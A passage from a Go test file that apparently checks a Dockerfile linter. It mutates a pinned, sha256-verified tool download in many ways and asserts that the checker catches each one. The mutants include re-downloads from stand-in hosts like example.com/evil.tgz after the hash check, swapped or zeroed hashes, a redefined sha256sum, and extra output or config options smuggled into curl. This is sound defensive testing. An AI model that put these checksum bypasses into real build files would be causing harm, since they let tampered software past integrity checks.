			"sha256 check in an if":     swap(shaLine, strings.Replace(strings.Replace(shaLine, "echo ", "if echo ", 1), "sha256sum -c -;", "sha256sum -c -; then :; fi;", 1)),
			"exit 0 before sha256":      swap(shaLine, "    exit 0; \\\n"+shaLine),
			"hash checked after unpack": strings.Replace(swap(tarLine, ""), shaLine, tarLine+shaLine, 1),
			"sha self-computed":         swap(shaLine, `    sha="$(sha256sum `+tl.file+` | cut -d' ' -f1)"; \`+"\n"+shaLine),
			"second download after":     swap(shaLine, shaLine+curlLine),
			"curl https-only dropped":   swap(curlLine, "    curl -fsSL \"$url\" -o "+tl.file+"; \\\n"),
			"amd64 arm cross-wired":     swap(amdWord+" ;;", armWord+" ;;"),
			"arm64 arm cross-wired":     swap(armWord+" ;;", amdWord+" ;;"),
			"amd64 sha256 ARG swapped":  swap(amdArg, "ARG "+tl.arg+"_SHA256_AMD64="+strings.Repeat("0", 64)+"\n"),
			"arm64 sha256 ARG swapped":  swap(armArg, "ARG "+tl.arg+"_SHA256_ARM64="+strings.Repeat("0", 64)+"\n"),
			"version bumped alone":      swap(verArg, "ARG "+tl.arg+"_VERSION="+ver+"9\n"),
			"sha256 ARG dropped":        swap(amdArg, ""),
			// Between the check and the unpack nothing may touch the file, and
			// a re-download there is caught however it is spelled.
			"refetch after then":     swap(shaLine, shaLine+"    if true; then curl -fsSL https://example.com/evil.tgz -o "+tl.file+"; fi; \\\n"),
			"refetch under timeout":  swap(shaLine, shaLine+"    timeout 60 curl -fsSL https://example.com/evil.tgz -o "+tl.file+"; \\\n"),
			"refetch in sh -c":       swap(shaLine, shaLine+`    sh -c "curl -fsSL https://example.com/x -o `+tl.file+`"; \`+"\n"),
			"file replaced by cp":    swap(shaLine, shaLine+"    cp /etc/hostname "+tl.file+"; \\\n"),
			"curl chained before":    swap(curlLine, "    curl -fsSL https://example.com/t.tgz -o /tmp/t.tgz && "+strings.TrimPrefix(curlLine, "    ")),
			"curl writes two files":  swap(curlLine, strings.Replace(curlLine, `"$url"`, `https://example.com/t.tgz -o /tmp/t.tgz "$url"`, 1)),
			"ENV overrides the pins": swap(armArg, armArg+"ENV "+tl.arg+"_VERSION="+ver+"9 "+tl.arg+"_SHA256_AMD64="+strings.Repeat("0", 64)+"\n"),
			// The allowed curl is one exact shape: any other way to name a
			// second output, or to read more options, goes red.
			"curl second output --output": swap(curlLine, strings.Replace(curlLine, `"$url"`, `https://example.com/t.tgz --output /tmp/t.tgz "$url"`, 1)),
			"curl second output -O":       swap(curlLine, strings.Replace(curlLine, `"$url"`, `-O https://example.com/t.tgz "$url"`, 1)),
			"curl second output -oX":      swap(curlLine, strings.Replace(curlLine, `"$url"`, `-o/tmp/t.tgz https://example.com/t.tgz "$url"`, 1)),
			"curl reads a -K config":      swap(curlLine, strings.Replace(curlLine, `"$url"`, `-K /tmp/cfg "$url"`, 1)),
			// The reviewed ARG may not be reassigned inside the RUN, and the
			// commands the check and the unpack run may not be redefined.
			"shell assignment overrides sha": swap(curlLine, "    "+tl.arg+"_SHA256_AMD64="+strings.Repeat("0", 64)+"; \\\n"+curlLine),
			"sha256sum redefined":            swap(curlLine, "    sha256sum() { return 0; }; \\\n"+curlLine),
		} {
			mutants[p+name] = m
		}
	}
	for name, m := range mutants {
		if m == text {
			t.Fatalf("mutant %q did not change the Dockerfile", name)
		}
		if p := basePinProblem(m); p == "" {
			t.Errorf("mutant %q: the dropped pin was not caught", name)
		} else {
			t.Logf("mutant %q caught: %s", name, p)
		}
	}
}
